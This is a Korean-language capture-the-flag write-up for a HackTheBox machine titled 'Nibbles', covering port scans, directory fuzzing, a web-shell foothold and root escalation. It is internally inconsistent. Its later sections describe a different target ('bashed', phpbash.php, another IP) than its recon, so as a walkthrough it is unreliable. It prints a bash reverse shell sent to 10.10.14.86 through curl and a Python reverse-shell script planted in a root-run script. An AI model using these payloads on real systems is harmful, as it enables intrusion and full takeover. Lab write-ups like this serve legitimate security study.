# Nibbles


|                |                  |
| -------------- | ---------------- |
| **Platform**   | HackTheBox       |
| **Type**       | Machine          |
| **OS**         | Linux            |
| **Difficulty** | Easy             |
| **Release**    | 2026-11-29       |
| **Solved**     | 2026-11-29       |
| **Status**     | Retired          |
| **IP**         | `10.129.139.144` |




## TL;DR

&lt;공격 흐름을 한두 줄로 요약&gt;

```
Recon → Enumeration → FootHold → User → Privilege Escalation → root
```

---

## 1. Recon

### Port Scan

```bash
nmap -p- --min-rate 1000 -oA full $ip
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```



```bash
nmap -sV -sC -p 80,22 $ip
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
```


| Port | Service | Notes               |
| :---- | :------- | :------------------- |
| 80   | HTTP    | Apache httpd 2.4.18 |
| 22   | SSH     | OpenSSH 7.2p2       |




## 2. Enumeration

### 80 port 서버 디렉토리 탐색

```bash
ffuf -u http://$ip/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -ac 302
```

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http:///FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

:: Progress: [29999/29999] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 29999 ::
```



```bash
ffuf -u http://$ip/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt   -e .php,.txt,.bak,.old,.zip -t 100 -ac
```

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.139.144/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt
 :: Extensions       : .php .txt .bak .old .zip 
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

index.html              [Status: 200, Size: 93, Words: 8, Lines: 17, Duration: 191ms]
.                       [Status: 200, Size: 93, Words: 8, Lines: 17, Duration: 191ms]
:: Progress: [102774/102774] :: Job [1/1] :: 520 req/sec :: Duration: [0:03:28] :: Errors: 0 ::
```



즉시 ffuf를 사용한 결과 아무 경로도 나오지 않았습니다. 그래서 index.html 결과를 확인해 보겠습니다



```
<b>Hello world!</b>














<!-- /nibbleblog/ directory. Nothing interesting here! -->
```

확인 결과 아래에 주석이 1개 있었습니다. /nibbleblog라는 경로로 블로그 사이트로 이동할 수 있는것 같았습니다.

사이트 접속 결과 화면이 나왔으며, 이를 이용해서 다시 디렉토리 탐색을 실행하겠습니다

```
 ffuf -u http://$ip/nibbleblog/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt  -ac 302
```

```
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.139.144/nibbleblog/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

admin                   [Status: 301, Size: 327, Words: 20, Lines: 10, Duration: 195ms]
content                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 192ms]
plugins                 [Status: 301, Size: 329, Words: 20, Lines: 10, Duration: 3090ms]
languages               [Status: 301, Size: 331, Words: 20, Lines: 10, Duration: 191ms]
themes                  [Status: 301, Size: 328, Words: 20, Lines: 10, Duration: 5102ms]
README                  [Status: 200, Size: 4628, Words: 589, Lines: 64, Duration: 193ms]
:: Progress: [29999/29999] :: Job [1/1] :: 208 req/sec :: Duration: [0:02:29] :: Errors: 1 ::
```



- admin
  - templates
  - js
  - ajax
  - kernel
  - views
  - controllers
  - boot
- content
  - private
  - tmp
  - public

## 3. Foothold

### Vulnerability

phpbash.php 파일을 이용한 원격 접속

### Exploitation

```bash
# 공격자 서버
nc -lvnp 4444
```



```bash
# 해킹 대상 서버
curl -X POST http://10.129.139.127/dev/phpbash.php   --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.14.86/4444 0>&1'"
```

phpbash.php 파일이 /dev/phpbash.php라는 경로에 존재하며 해당 경로로 POST 요청을 보내서 원격 접속이 가능하다는것을 알수 있었습니다. 따라서 이를 이용해서 netcat으로 공격자 terminal을 통해서 접속 시도를 해보겠습니다.



## 4. User

```bash
sudo -l

Matching Defaults entries for www-data on bashed:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on bashed:
    (scriptmanager : scriptmanager) NOPASSWD: ALL
```

다음 결과상 script manager라는 계정이 아무 패스워드 없이 접근이 가능하다는 사실을 알 수 있었습니다.



```bash
sudo -u scriptmanager /bin/bash
id
uid=1001(scriptmanager) gid=1001(scriptmanager) groups=1001(scriptmanager)
```



## 5. Privilege Escalation

### Enumeration

```bash
ls -al /scripts
total 16
drwxrwxr--  2 scriptmanager scriptmanager 4096 Jun  2  2022 .
drwxr-xr-x 23 root          root          4096 Jun  2  2022 ..
-rw-r--r--  1 scriptmanager scriptmanager   58 Dec  4  2017 test.py
-rw-r--r--  1 root          root            12 Nov 28 22:13 test.txt
```

scriptmanager로 test.py라는 계정의 쓰기 권한이 존재하는 것을 알수 있습니다.

이를 이용해서 권한 상승을 노려보겠습니다.



### Exploitation

```bash
cat > /scripts/test.py << 'EOF'
import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.14.86",5555))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")
EOF
```

다음과 같이 코드를 수정하고 nc를 이용해서 5555 포트를 활성화 하겠습니다

```bash
nc -lvnp 5555
```



1분이 지나면 해당 netcat으로 root 계정으로 접속한 것을 확인할 수 있습니다.

## Credentials


| User          | Password / Hash | Source          |
| :------------- | :--------------- | :--------------- |
| www-data      | NONE            | default account |
| scriptmanager | NOT PASSWORD    | sudo -l         |
| root          | NONE            | test.py         |


## Lessons Learned

- 리눅스 권한상승 3대 정찰 명령
  - sudo -l  : 내가 다른 계정으로 뭘 실행할 수 있는가?
  - cat /etc/passwd : 어떤 계정들이 있나?
  - find / -perm -4000 2&gt;/dev/null : SUID 바이너리 (권한 상승 후보)
- 

## References

- phpbash.php :

